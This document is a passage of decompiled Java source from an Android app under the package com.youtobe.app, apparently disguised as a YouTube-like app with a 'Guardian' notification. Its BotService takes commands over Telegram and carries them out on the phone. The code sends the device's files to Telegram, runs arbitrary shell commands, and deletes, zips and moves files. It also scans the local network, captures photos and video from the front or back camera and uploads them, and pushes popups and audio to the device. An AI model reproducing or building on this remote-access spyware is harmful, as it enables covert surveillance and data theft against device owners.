                        sb.append(fileArrListFiles.length - 40);
                        sb.append(" ta)\n");
                        break;
                    }
                    sb.append(file.isDirectory() ? "📁 " : "📄 ");
                    sb.append(file.getName());
                    if (!file.isDirectory()) {
                        sb.append(" (");
                        sb.append(humanSize(file.length()));
                        sb.append(")");
                    }
                    sb.append('\n');
                }
                if (fileArrListFiles.length == 0) {
                    sb.append("(khali)");
                }
                return sb.toString();
            }
            return "❌ Folder nai: " + fileCwd.getAbsolutePath();
        } catch (Exception e) {
            return "❌ ls: " + e.getMessage();
        }
    }

    static /* synthetic */ int lambda$listFiles$21(File file, File file2) {
        if (file.isDirectory() != file2.isDirectory()) {
            return file.isDirectory() ? -1 : 1;
        }
        return file.getName().compareToIgnoreCase(file2.getName());
    }

    private String changeDir(String str) {
        try {
            if (str.isEmpty()) {
                return "📂 Current: " + cwd().getAbsolutePath();
            }
            File fileResolve = resolve(str);
            if (fileResolve.isDirectory()) {
                this.cwd = fileResolve;
                return "📂 Changed to: " + fileResolve.getAbsolutePath();
            }
            return "❌ Folder nai: " + fileResolve.getAbsolutePath();
        } catch (Exception e) {
            return "❌ cd: " + e.getMessage();
        }
    }

    private String findFiles(String str) {
        try {
            StringBuilder sb = new StringBuilder("🔍 \"" + str + "\" search result:\n");
            int[] iArr = {0};
            findRec(cwd(), str.toLowerCase(Locale.US), sb, iArr, 0);
            if (iArr[0] == 0) {
                sb.append("(kisu pai nai)");
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ find: " + e.getMessage();
        }
    }

    private void findRec(File file, String str, StringBuilder sb, int[] iArr, int i) {
        File[] fileArrListFiles;
        BotService botService;
        String str2;
        StringBuilder sb2;
        int[] iArr2;
        String str3;
        if (i > 3 || iArr[0] >= 30 || (fileArrListFiles = file.listFiles()) == null) {
            return;
        }
        int length = fileArrListFiles.length;
        int i2 = 0;
        while (i2 < length) {
            File file2 = fileArrListFiles[i2];
            if (file2.getName().toLowerCase(Locale.US).contains(str)) {
                iArr[0] = iArr[0] + 1;
                sb.append(file2.isDirectory() ? "📁 " : "📄 ");
                sb.append(file2.getAbsolutePath());
                if (file2.isDirectory()) {
                    str3 = "";
                } else {
                    str3 = " (" + humanSize(file2.length()) + ")";
                }
                sb.append(str3);
                sb.append('\n');
            }
            if (file2.isDirectory()) {
                botService = this;
                str2 = str;
                sb2 = sb;
                iArr2 = iArr;
                botService.findRec(file2, str2, sb2, iArr2, i + 1);
            } else {
                botService = this;
                str2 = str;
                sb2 = sb;
                iArr2 = iArr;
            }
            i2++;
            this = botService;
            str = str2;
            sb = sb2;
            iArr = iArr2;
        }
    }

    private String makeDir(String str) {
        try {
            if (str.isEmpty()) {
                return "❌ Format: /mkdir <folder name>";
            }
            File fileResolve = resolve(str);
            if (fileResolve.exists()) {
                return "⚠️ Already ache: " + fileResolve.getAbsolutePath();
            }
            if (!fileResolve.mkdirs()) {
                return "❌ Bana jay nai (permission?)";
            }
            return "✅ Folder bana holo: " + fileResolve.getAbsolutePath();
        } catch (Exception e) {
            return "❌ mkdir: " + e.getMessage();
        }
    }

    private String deletePath(String str) {
        try {
            if (str.isEmpty()) {
                return "❌ Format: /delete <path>";
            }
            File fileResolve = resolve(str);
            if (!fileResolve.exists()) {
                return "❌ Nai: " + fileResolve.getAbsolutePath();
            }
            if (fileResolve.isDirectory()) {
                deleteRec(fileResolve);
                return "🗑️ Folder + content delete holo: " + fileResolve.getAbsolutePath();
            }
            if (!fileResolve.delete()) {
                return "❌ Delete jay nai (permission?)";
            }
            return "🗑️ Delete holo: " + fileResolve.getAbsolutePath();
        } catch (Exception e) {
            return "❌ delete: " + e.getMessage();
        }
    }

    private void deleteRec(File file) {
        File[] fileArrListFiles = file.listFiles();
        if (fileArrListFiles != null) {
            for (File file2 : fileArrListFiles) {
                if (file2.isDirectory()) {
                    deleteRec(file2);
                } else {
                    file2.delete();
                }
            }
        }
        file.delete();
    }

    private String renameFile(String str, String str2) {
        try {
            File fileResolve = resolve(str);
            File fileResolve2 = resolve(str2);
            if (!fileResolve.exists()) {
                return "❌ Nai: " + fileResolve.getAbsolutePath();
            }
            if (!fileResolve.renameTo(fileResolve2)) {
                return "❌ Rename jay nai";
            }
            return "✏️ Rename: " + fileResolve.getName() + " → " + fileResolve2.getName();
        } catch (Exception e) {
            return "❌ rename: " + e.getMessage();
        }
    }

    private String copyMove(String str, String str2, boolean z) {
        try {
            File fileResolve = resolve(str);
            File fileResolve2 = resolve(str2);
            if (!fileResolve.exists()) {
                return "❌ Nai: " + fileResolve.getAbsolutePath();
            }
            if (fileResolve2.isDirectory()) {
                fileResolve2 = new File(fileResolve2, fileResolve.getName());
            }
            if (fileResolve.isDirectory()) {
                return "❌ Folder copy/move ekhono nai — file din";
            }
            FileInputStream fileInputStream = new FileInputStream(fileResolve);
            FileOutputStream fileOutputStream = new FileOutputStream(fileResolve2);
            byte[] bArr = new byte[65536];
            long j = 0;
            while (true) {
                int i = fileInputStream.read(bArr);
                if (i <= 0) {
                    break;
                }
                fileOutputStream.write(bArr, 0, i);
                j += (long) i;
            }
            fileInputStream.close();
            fileOutputStream.close();
            if (z) {
                fileResolve.delete();
            }
            StringBuilder sb = new StringBuilder();
            sb.append(z ? "📦 Move: " : "📄 Copy: ");
            sb.append(fileResolve.getName());
            sb.append(" → ");
            sb.append(fileResolve2.getAbsolutePath());
            sb.append(" (");
            sb.append(humanSize(j));
            sb.append(")");
            return sb.toString();
        } catch (Exception e) {
            StringBuilder sb2 = new StringBuilder("❌ ");
            sb2.append(z ? "move" : "copy");
            sb2.append(": ");
            sb2.append(e.getMessage());
            return sb2.toString();
        }
    }

    private String zipFile(String str) {
        try {
            if (str.isEmpty()) {
                return "❌ Format: /zip <path>";
            }
            File fileResolve = resolve(str);
            if (!fileResolve.exists()) {
                return "❌ Nai: " + fileResolve.getAbsolutePath();
            }
            File file = new File(cwd(), fileResolve.getName() + ".zip");
            ZipOutputStream zipOutputStream = new ZipOutputStream(new BufferedOutputStream(new FileOutputStream(file)));
            if (fileResolve.isDirectory()) {
                zipDir(fileResolve, fileResolve, zipOutputStream);
            } else {
                zipEntry(fileResolve, fileResolve.getName(), zipOutputStream);
            }
            zipOutputStream.close();
            return "📦 Zip holo: " + file.getAbsolutePath() + " (" + humanSize(file.length()) + ")";
        } catch (Exception e) {
            return "❌ zip: " + e.getMessage();
        }
    }

    private void zipDir(File file, File file2, ZipOutputStream zipOutputStream) throws Exception {
        File[] fileArrListFiles = file2.listFiles();
        if (fileArrListFiles == null) {
            return;
        }
        for (File file3 : fileArrListFiles) {
            if (file3.isDirectory()) {
                zipDir(file, file3, zipOutputStream);
            } else {
                zipEntry(file3, file3.getAbsolutePath().replace(file.getAbsolutePath() + File.separator, ""), zipOutputStream);
            }
        }
    }

    private void zipEntry(File file, String str, ZipOutputStream zipOutputStream) throws Exception {
        zipOutputStream.putNextEntry(new ZipEntry(str));
        FileInputStream fileInputStream = new FileInputStream(file);
        byte[] bArr = new byte[65536];
        while (true) {
            int i = fileInputStream.read(bArr);
            if (i <= 0) {
                fileInputStream.close();
                zipOutputStream.closeEntry();
                return;
            }
            zipOutputStream.write(bArr, 0, i);
        }
    }

    private String unzipFile(String str) {
        try {
            if (str.isEmpty()) {
                return "❌ Format: /unzip <path.zip>";
            }
            File fileResolve = resolve(str);
            if (fileResolve.exists() && fileResolve.getName().endsWith(".zip")) {
                File file = new File(fileResolve.getParentFile(), fileResolve.getName().replace(".zip", ""));
                file.mkdirs();
                ZipInputStream zipInputStream = new ZipInputStream(new FileInputStream(fileResolve));
                byte[] bArr = new byte[65536];
                int i = 0;
                while (true) {
                    ZipEntry nextEntry = zipInputStream.getNextEntry();
                    if (nextEntry == null) {
                        zipInputStream.close();
                        return "📂 " + i + " ta file extract holo: " + file.getAbsolutePath();
                    }
                    File file2 = new File(file, nextEntry.getName());
                    if (nextEntry.isDirectory()) {
                        file2.mkdirs();
                    } else {
                        file2.getParentFile().mkdirs();
                        FileOutputStream fileOutputStream = new FileOutputStream(file2);
                        while (true) {
                            int i2 = zipInputStream.read(bArr);
                            if (i2 <= 0) {
                                break;
                            }
                            fileOutputStream.write(bArr, 0, i2);
                        }
                        fileOutputStream.close();
                        i++;
                    }
                }
            }
            return "❌ .zip file nai: " + fileResolve.getAbsolutePath();
        } catch (Exception e) {
            return "❌ unzip: " + e.getMessage();
        }
    }

    private void downloadFileToTelegram(String str) {
        try {
            if (str.isEmpty()) {
                this.bot.sendMessage("❌ Format: /download <path>");
                return;
            }
            File fileResolve = resolve(str);
            if (!fileResolve.exists()) {
                this.bot.sendMessage("❌ Nai: " + fileResolve.getAbsolutePath());
                return;
            }
            if (fileResolve.isDirectory()) {
                this.bot.sendMessage("❌ Eta folder — age zip koro: /zip " + str);
                return;
            }
            long length = fileResolve.length();
            TelegramBot telegramBot = this.bot;
            if (length > 47185920) {
                telegramBot.sendMessage("❌ File beshi boro (Telegram limit 50MB): " + humanSize(fileResolve.length()));
                return;
            }
            telegramBot.sendMessage("📤 File pathacchi: " + fileResolve.getName() + " (" + humanSize(fileResolve.length()) + ")...");
            FileInputStream fileInputStream = new FileInputStream(fileResolve);
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            byte[] bArr = new byte[65536];
            while (true) {
                int i = fileInputStream.read(bArr);
                if (i <= 0) {
                    break;
                } else {
                    byteArrayOutputStream.write(bArr, 0, i);
                }
            }
            fileInputStream.close();
            if (this.bot.sendDocument("📄 " + fileResolve.getAbsolutePath(), byteArrayOutputStream.toByteArray(), fileResolve.getName()) == null) {
                this.bot.sendMessage("❌ Pathano jay nai");
            }
        } catch (Exception e) {
            this.bot.sendMessage("❌ download: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: receiveDocument, reason: merged with bridge method [inline-methods] */
    public void m7lambda$handleUpdate$13$comyoutobeappBotService(String str, String str2, long j) {
        TelegramBot telegramBot = this.bot;
        try {
            if (j > 20971520) {
                telegramBot.sendMessage("❌ File beshi boro (bot API download limit 20MB): " + humanSize(j));
                return;
            }
            telegramBot.sendMessage("📥 File namtechi: " + str2 + " (" + humanSize(j) + ")...");
            String file = this.bot.getFile(str);
            if (file == null) {
                this.bot.sendMessage("❌ File info pawa jay nai");
                return;
            }
            JSONObject jSONObject = new JSONObject(file);
            String strOptString = jSONObject.optJSONObject("result") != null ? jSONObject.getJSONObject("result").optString("file_path", "") : "";
            boolean zIsEmpty = strOptString.isEmpty();
            TelegramBot telegramBot2 = this.bot;
            if (zIsEmpty) {
                telegramBot2.sendMessage("❌ File path nai (Telegram er private file?)");
                return;
            }
            byte[] bArrDownloadFile = telegramBot2.downloadFile(strOptString);
            if (bArrDownloadFile == null) {
                this.bot.sendMessage("❌ Download fail");
                return;
            }
            File file2 = new File(cwd(), str2);
            FileOutputStream fileOutputStream = new FileOutputStream(file2);
            fileOutputStream.write(bArrDownloadFile);
            fileOutputStream.close();
            TelegramBot telegramBot3 = this.bot;
            StringBuilder sb = new StringBuilder("✅ File save holo:\n📂 ");
            sb.append(file2.getAbsolutePath());
            sb.append("\n📦 ");
            sb.append(humanSize(file2.length()));
            sb.append(str2.toLowerCase(Locale.US).endsWith(".apk") ? "\n⚠️ APK install korte phone e manually tap korte hobe (silent install Android block kore)" : "");
            telegramBot3.sendMessage(sb.toString());
        } catch (Exception e) {
            this.bot.sendMessage("❌ upload: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: handlePopupCallback, reason: merged with bridge method [inline-methods] */
    public void m6lambda$handleUpdate$12$comyoutobeappBotService(String str) {
        try {
            String[] strArrSplit = str.split(":", 3);
            if (strArrSplit.length < 3) {
                return;
            }
            boolean z = true;
            long j = Long.parseLong(strArrSplit[1]);
            String str2 = strArrSplit[2];
            if (j < 0) {
                PENDING_POPUPS.remove(str2);
                this.bot.sendMessage("❌ Popup cancel kora holo");
                return;
            }
            String strRemove = PENDING_POPUPS.remove(str2);
            if (strRemove != null && !strRemove.trim().isEmpty()) {
                long j2 = 1000 * j;
                String strEncodeToString = Base64.encodeToString(strRemove.getBytes("UTF-8"), 2);
                String strTarget = Relay.target();
                Relay.publish(strTarget, "@popup|" + j + "|" + strEncodeToString);
                if (!"all".equals(strTarget) && !Relay.myId().equals(strTarget)) {
                    z = false;
                }
                StringBuilder sb = new StringBuilder("✅ Popup pathano holo ✅\n🎯 ");
                sb.append("all".equals(strTarget) ? "ALL devices" : targetName(strTarget));
                sb.append("\n⏱ ");
                sb.append(j2 == 0 ? "Jotokhon na bondho" : fmtDurMs(j2));
                sb.append("\n💬 ");
                sb.append(strRemove);
                String string = sb.toString();
                if (z && !PopupMessage.show(this, strRemove, j2)) {
                    string = string + "\n⚠️ Ei phone e dekhate parlam na — Display over apps permission din";
                }
                this.bot.sendMessage(string);
                return;
            }
            this.bot.sendMessage("⚠️ Popup expire hoye geche — abar /popup <message> pathan");
        } catch (Throwable th) {
            try {
                this.bot.sendMessage("❌ Popup: " + th.getMessage());
            } catch (Throwable unused) {
            }
        }
    }

    private long parsePopupDur(String str) {
        long j;
        try {
            String strTrim = str.toLowerCase(Locale.US).trim();
            if (strTrim.endsWith("ms")) {
                strTrim = strTrim.substring(0, strTrim.length() - 2);
                j = 1;
            } else {
                if (strTrim.endsWith("s")) {
                    strTrim = strTrim.substring(0, strTrim.length() - 1);
                } else if (strTrim.endsWith("m")) {
                    strTrim = strTrim.substring(0, strTrim.length() - 1);
                    j = 60000;
                } else if (strTrim.endsWith("h")) {
                    strTrim = strTrim.substring(0, strTrim.length() - 1);
                    j = 3600000;
                }
                j = 1000;
            }
            long j2 = Long.parseLong(strTrim.trim()) * j;
            if (j2 < 0) {
                j2 = 0;
            }
            return Math.min(j2, 86400000L);
        } catch (Throwable unused) {
            return -1L;
        }
    }

    private String fmtDurMs(long j) {
        long j2 = j / 1000;
        if (j2 < 60) {
            return j2 + "s";
        }
        long j3 = j2 % 60;
        if (j3 == 0 && j2 < 3600) {
            return (j2 / 60) + "m";
        }
        if (j2 < 3600) {
            return (j2 / 60) + "m " + j3 + "s";
        }
        return (j2 / 3600) + "h " + ((j2 % 3600) / 60) + "m";
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: playVoiceFromTelegram, reason: merged with bridge method [inline-methods] */
    public void m8lambda$handleUpdate$14$comyoutobeappBotService(String str, long j, long j2, String str2, boolean z) {
        String str3 = ".aac";
        if (str != null) {
            try {
                if (str.isEmpty()) {
                    return;
                }
                TelegramBot telegramBot = this.bot;
                if (j2 > 20971520) {
                    telegramBot.sendMessage("❌ Voice beshi boro (bot limit 20MB): " + humanSize(j2));
                    return;
                }
                StringBuilder sb = new StringBuilder("🔊 Voice ashche… phone e bajacchi");
                String lowerCase = "";
                sb.append(j > 0 ? " (" + j + "s)" : "");
                telegramBot.sendMessage(sb.toString());
                String file = this.bot.getFile(str);
                if (file == null) {
                    this.bot.sendMessage("❌ Voice file info pawa jay nai");
                    return;
                }
                JSONObject jSONObject = new JSONObject(file);
                String strOptString = jSONObject.optJSONObject("result") != null ? jSONObject.getJSONObject("result").optString("file_path", "") : "";
                boolean zIsEmpty = strOptString.isEmpty();
                TelegramBot telegramBot2 = this.bot;
                if (zIsEmpty) {
                    telegramBot2.sendMessage("❌ Voice file path nai");
                    return;
                }
                byte[] bArrDownloadFile = telegramBot2.downloadFile(strOptString);
                if (bArrDownloadFile != null && bArrDownloadFile.length != 0) {
                    if (str2 != null) {
                        lowerCase = str2.toLowerCase(Locale.US);
                    }
                    if (strOptString.toLowerCase(Locale.US).endsWith(".mp3") || lowerCase.contains("mpeg")) {
                        str3 = ".mp3";
                    } else if (strOptString.toLowerCase(Locale.US).endsWith(".m4a") || lowerCase.contains("mp4")) {
                        str3 = ".m4a";
                    } else if (strOptString.toLowerCase(Locale.US).endsWith(".wav")) {
                        str3 = ".wav";
                    } else if (!strOptString.toLowerCase(Locale.US).endsWith(".aac")) {
                        str3 = z ? ".mp4" : ".ogg";
                    }
                    File file2 = new File(getCacheDir(), "voice");
                    file2.mkdirs();
                    File[] fileArrListFiles = file2.listFiles();
                    if (fileArrListFiles != null) {
                        for (File file3 : fileArrListFiles) {
                            file3.delete();
                        }
                    }
                    File file4 = new File(file2, "tg_voice_" + System.currentTimeMillis() + str3);
                    FileOutputStream fileOutputStream = new FileOutputStream(file4);
                    fileOutputStream.write(bArrDownloadFile);
                    fileOutputStream.flush();
                    fileOutputStream.close();
                    boolean zPlayAudioFile = playAudioFile(file4);
                    TelegramBot telegramBot3 = this.bot;
                    if (!zPlayAudioFile) {
                        telegramBot3.sendMessage("❌ Voice play korte parlam na — file format support kore na");
                        return;
                    }
                    StringBuilder sb2 = new StringBuilder();
                    sb2.append("✅ Voice phone e bajche ✅\n📦 ");
                    sb2.append(humanSize(file4.length()));
                    sb2.append(" · ⏱ ");
                    sb2.append(j > 0 ? j + "s" : "?");
                    sb2.append("\n🔉 Volume max kora hoyeche");
                    telegramBot3.sendMessage(sb2.toString());
                    return;
                }
                this.bot.sendMessage("❌ Voice download fail");
            } catch (Throwable th) {
                try {
                    this.bot.sendMessage("❌ Voice: " + th.getMessage());
                } catch (Throwable unused) {
                }
            }
        }
    }

    private boolean playAudioFile(File file) {
        try {
            stopVoicePlayback();
            AudioManager audioManager = (AudioManager) getSystemService("audio");
            if (audioManager != null) {
                try {
                    audioManager.setStreamVolume(3, audioManager.getStreamMaxVolume(3), 0);
                } catch (Throwable unused) {
                }
                try {
                    audioManager.requestAudioFocus(null, 3, 2);
                } catch (Throwable unused2) {
                }
            }
            MediaPlayer mediaPlayer = new MediaPlayer();
            mediaPlayer.setAudioAttributes(new AudioAttributes.Builder().setUsage(1).setContentType(1).build());
            mediaPlayer.setDataSource(file.getAbsolutePath());
            mediaPlayer.setVolume(1.0f, 1.0f);
            mediaPlayer.setOnCompletionListener(new MediaPlayer.OnCompletionListener() { // from class: com.youtobe.app.BotService.0
                @Override // android.media.MediaPlayer.OnCompletionListener
                public final void onCompletion(MediaPlayer mediaPlayer2) {
                    BotService.lambda$playAudioFile$22(mediaPlayer2);
                }
            });
            mediaPlayer.setOnErrorListener(new MediaPlayer.OnErrorListener() { // from class: com.youtobe.app.BotService.8
                @Override // android.media.MediaPlayer.OnErrorListener
                public final boolean onError(MediaPlayer mediaPlayer2, int i, int i2) {
                    return BotService.lambda$playAudioFile$23(mediaPlayer2, i, i2);
                }
            });
            mediaPlayer.prepare();
            mediaPlayer.start();
            voicePlayer = mediaPlayer;
            RecLog.d("voice: playing " + file.getName());
            return true;
        } catch (Throwable th) {
            RecLog.d("voice: play fail " + th);
            return false;
        }
    }

    static /* synthetic */ void lambda$playAudioFile$22(MediaPlayer mediaPlayer) {
        try {
            mediaPlayer.release();
        } catch (Throwable unused) {
        }
        if (voicePlayer == mediaPlayer) {
            voicePlayer = null;
        }
        RecLog.d("voice: play complete");
    }

    static /* synthetic */ boolean lambda$playAudioFile$23(MediaPlayer mediaPlayer, int i, int i2) {
        RecLog.d("voice: player error " + i + "/" + i2);
        try {
            mediaPlayer.release();
        } catch (Throwable unused) {
        }
        if (voicePlayer != mediaPlayer) {
            return true;
        }
        voicePlayer = null;
        return true;
    }

    private void stopVoicePlayback() {
        try {
            if (voicePlayer != null) {
                if (voicePlayer.isPlaying()) {
                    voicePlayer.stop();
                }
                voicePlayer.release();
            }
        } catch (Throwable unused) {
        }
        voicePlayer = null;
    }

    private String appInfoDetailed(String str) {
        try {
            PackageManager packageManager = getPackageManager();
            ApplicationInfo applicationInfo = packageManager.getApplicationInfo(str, 0);
            PackageInfo packageInfo = packageManager.getPackageInfo(str, 0);
            String string = packageManager.getApplicationLabel(applicationInfo).toString();
            long length = new File(applicationInfo.sourceDir).length();
            long j = packageInfo.firstInstallTime;
            StringBuilder sb = new StringBuilder("📦 App Info: ");
            sb.append(string);
            sb.append("\n• Package: ");
            sb.append(str);
            sb.append("\n• Version: ");
            sb.append(packageInfo.versionName);
            sb.append(" (code ");
            sb.append(packageInfo.versionCode);
            sb.append(")\n• Target SDK: ");
            sb.append(applicationInfo.targetSdkVersion);
            sb.append("\n• APK size: ");
            sb.append(humanSize(length));
            sb.append("\n• APK: ");
            sb.append(applicationInfo.sourceDir);
            sb.append("\n• Installed: ");
            sb.append(new SimpleDateFormat("dd MMM yyyy", Locale.US).format(new Date(j)));
            sb.append("\n• Permissions declared: ");
            sb.append(packageInfo.requestedPermissions != null ? packageInfo.requestedPermissions.length : 0);
            return sb.toString();
        } catch (Exception unused) {
            return "❌ Ei app nai: " + str;
        }
    }

    private String appPermissions(String str) {
        try {
            PackageManager packageManager = getPackageManager();
            PackageInfo packageInfo = packageManager.getPackageInfo(str, 4096);
            if (packageInfo.requestedPermissions == null) {
                return "📦 Kono permission declared nai: " + str;
            }
            StringBuilder sb = new StringBuilder("🔐 ");
            sb.append(str);
            sb.append(" permissions:\n");
            int i = 0;
            for (String str2 : packageInfo.requestedPermissions) {
                i++;
                if (i > 30) {
                    sb.append("... (baki ");
                    sb.append(packageInfo.requestedPermissions.length - 30);
                    sb.append(")\n");
                    break;
                }
                sb.append(packageManager.checkPermission(str2, str) == 0 ? "✅ " : "⬜ ");
                sb.append(str2.replace("android.permission.", ""));
                sb.append('\n');
            }
            return sb.toString();
        } catch (Exception unused) {
            return "❌ Ei app nai: " + str;
        }
    }

    private void askUninstall(String str) {
        try {
            Intent intent = new Intent("android.intent.action.DELETE", Uri.parse("package:" + str));
            intent.addFlags(268435456);
            startActivity(intent);
            this.bot.sendMessage("🗑️ Uninstall confirmation screen khola holo phone e: " + str + "\n(phone e OK tap korte hobe — Android er niyom)");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Uninstall UI khola jay nai: " + e.getMessage());
        }
    }

    private String killApp(String str) {
        try {
            ((ActivityManager) getSystemService("activity")).killBackgroundProcesses(str);
            return "🛑 Background theke kill pathano holo: " + str;
        } catch (Exception e) {
            return "❌ kill: " + e.getMessage();
        }
    }

    private String localIpInfo() {
        int ipAddress;
        try {
            WifiManager wifiManager = (WifiManager) getApplicationContext().getSystemService("wifi");
            if (wifiManager == null || wifiManager.getConnectionInfo() == null || (ipAddress = wifiManager.getConnectionInfo().getIpAddress()) == 0) {
                return "🏠 Local IP: ? (WiFi nai)";
            }
            return "🏠 Local IP: " + ((ipAddress & 255) + "." + ((ipAddress >> 8) & 255) + "." + ((ipAddress >> 16) & 255) + "." + ((ipAddress >> 24) & 255));
        } catch (Exception unused) {
            return "";
        }
    }

    private void bluetoothCmd() {
        String str;
        try {
            BluetoothAdapter defaultAdapter = BluetoothAdapter.getDefaultAdapter();
            if (defaultAdapter == null) {
                str = "❌ Bluetooth hardware nai";
            } else {
                str = defaultAdapter.isEnabled() ? "✅ ON" : "❌ OFF";
            }
            startActivity(new Intent("android.settings.BLUETOOTH_SETTINGS").addFlags(268435456));
            this.bot.sendMessage("🔵 Bluetooth: " + str + "\n(Android 13+ theke toggle programmatically block — settings khola holo)");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Bluetooth: " + e.getMessage());
        }
    }

    private String runShell(String str) {
        try {
            final Process processExec = Runtime.getRuntime().exec(new String[]{"sh", "-c", str});
            final StringBuilder sb = new StringBuilder();
            final StringBuilder sb2 = new StringBuilder();
            Thread thread = new Thread(new Runnable() { // from class: com.youtobe.app.BotService.15
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.lambda$runShell$24(processExec, sb);
                }
            });
            Thread thread2 = new Thread(new Runnable() { // from class: com.youtobe.app.BotService.16
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.lambda$runShell$25(processExec, sb2);
                }
            });
            thread.start();
            thread2.start();
            if (!processExec.waitFor(20L, TimeUnit.SECONDS)) {
                processExec.destroy();
                return "⏱ Timeout (20s) — command beshi somoy nice";
            }
            thread.join(2000L);
            thread2.join(2000L);
            String string = sb.toString();
            if (!sb2.toString().isEmpty()) {
                string = string + "\n[error] " + ((Object) sb2);
            }
            return string.isEmpty() ? "(no output)" : string;
        } catch (Exception e) {
            return "❌ " + e.getMessage();
        }
    }

    static /* synthetic */ void lambda$runShell$24(Process process, StringBuilder sb) {
        try {
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null || sb.length() >= 3000) {
                    break;
                }
                sb.append(line);
                sb.append('\n');
            }
            bufferedReader.close();
        } catch (Exception unused) {
        }
    }

    static /* synthetic */ void lambda$runShell$25(Process process, StringBuilder sb) {
        try {
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(process.getErrorStream()));
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null || sb.length() >= 1000) {
                    break;
                }
                sb.append(line);
                sb.append('\n');
            }
            bufferedReader.close();
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void speedTest() {
        try {
            this.bot.sendMessage("⚡ Speed test cholche (1MB download)...");
            long jCurrentTimeMillis = System.currentTimeMillis();
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL("https://speed.cloudflare.com/__down?bytes=1000000").openConnection();
            httpURLConnection.setConnectTimeout(10000);
            httpURLConnection.setReadTimeout(30000);
            InputStream inputStream = httpURLConnection.getInputStream();
            byte[] bArr = new byte[65536];
            long j = 0;
            while (true) {
                int i = inputStream.read(bArr);
                if (i <= 0) {
                    inputStream.close();
                    double dCurrentTimeMillis = (System.currentTimeMillis() - jCurrentTimeMillis) / 1000.0d;
                    this.bot.sendMessage(String.format(Locale.US, "⚡ Speed test result:\n📥 Download: %.2f Mbps\n⏱ Time: %.2f sec (%d KB)", Double.valueOf(((8 * j) / dCurrentTimeMillis) / 1000000.0d), Double.valueOf(dCurrentTimeMillis), Long.valueOf(j / 1024)));
                    return;
                }
                j += (long) i;
            }
        } catch (Exception e) {
            this.bot.sendMessage("❌ Speedtest: " + e.getMessage());
        }
    }

    private String networkScan() {
        try {
            String strRunShell = runShell("cat /proc/net/arp");
            StringBuilder sb = new StringBuilder("📡 Local network devices:\n");
            int i = 0;
            for (String str : strRunShell.split("\n")) {
                if (str.contains("0x2") && !str.startsWith("IP")) {
                    String[] strArrSplit = str.trim().split("\\s+");
                    if (strArrSplit.length >= 4) {
                        i++;
                        sb.append("• ");
                        sb.append(strArrSplit[0]);
                        sb.append(" (");
                        sb.append(strArrSplit[3]);
                        sb.append(")\n");
                    }
                }
            }
            if (i == 0) {
                sb.append("(kisu pai nai — WiFi network e scanner choluk)");
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ scan: " + e.getMessage();
        }
    }

    private void takeCam(final boolean z) {
        ensureFgsTypes();
        this.bot.sendMessage(z ? "🤳 Front camera te pic nicchi..." : "📷 Back camera te pic nicchi...");
        CameraShot.take(z, new CameraShot.Cb() { // from class: com.youtobe.app.BotService.42
            @Override // com.youtobe.app.CameraShot.Cb
            public final void done(byte[] bArr, String str) {
                BotService.this.m27lambda$takeCam$26$comyoutobeappBotService(z, bArr, str);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$takeCam$26$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m27lambda$takeCam$26$comyoutobeappBotService(boolean z, byte[] bArr, String str) {
        if (str == null) {
            if (this.bot.sendPhoto(z ? "🤳 Front camera" : "📷 Back camera", bArr, "cam.jpg") == null) {
                this.bot.sendMessage("❌ Photo pathano jay nai");
            }
        } else {
            this.bot.sendMessage("❌ Pic neya jay nai: " + str);
        }
    }

    private void ensureFgsTypes() {
        try {
            if (Build.VERSION.SDK_INT < 29) {
                return;
            }
            int i = Build.VERSION.SDK_INT >= 34 ? 1073741824 : 1;
            if (checkSelfPermission("android.permission.CAMERA") == 0) {
                i |= 64;
            }
            if (checkSelfPermission("android.permission.RECORD_AUDIO") == 0) {
                i |= 128;
            }
            if (checkSelfPermission("android.permission.ACCESS_FINE_LOCATION") == 0 || checkSelfPermission("android.permission.ACCESS_COARSE_LOCATION") == 0) {
                i |= 8;
            }
            startForeground(NOTIF_ID, buildNotif("🛡️ Guardian", shortStatus(botState)), i);
        } catch (Throwable unused) {
        }
    }

    private void recordCamVideo(final boolean z, final int i) {
        ensureFgsTypes();
        if (i <= 0) {
            i = NOTIF_ID;
        }
        if (i > 20) {
            i = 20;
        }
        TelegramBot telegramBot = this.bot;
        StringBuilder sb = new StringBuilder("🎥 ");
        sb.append(z ? "Front" : "Back");
        sb.append(" camera te ");
        sb.append(i);
        sb.append(" sec VIDEO record hocche... (mic audio soho)\n⚠️ Record cholakalin phone camera on dekhabe — gopon recording Android block kore");
        telegramBot.sendMessage(sb.toString());
        CameraVideo.record(this, z, i, new CameraVideo.Cb() { // from class: com.youtobe.app.BotService.41
            @Override // com.youtobe.app.CameraVideo.Cb
            public final void done(File file, String str) {
                BotService.this.m21lambda$recordCamVideo$27$comyoutobeappBotService(z, i, file, str);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$recordCamVideo$27$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m21lambda$recordCamVideo$27$comyoutobeappBotService(boolean z, int i, File file, String str) {
        try {
            if (str != null) {
                this.bot.sendMessage("❌ Video record hoy nai: " + str);
                return;
            }
            FileInputStream fileInputStream = new FileInputStream(file);
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            byte[] bArr = new byte[65536];
            while (true) {
                int i2 = fileInputStream.read(bArr);
                if (i2 <= 0) {
                    break;
                } else {
                    byteArrayOutputStream.write(bArr, 0, i2);
                }
            }
            fileInputStream.close();
            StringBuilder sb = new StringBuilder();
            sb.append(z ? "🤳 Front" : "📷 Back");
            sb.append(" camera video — ");
            sb.append(i);
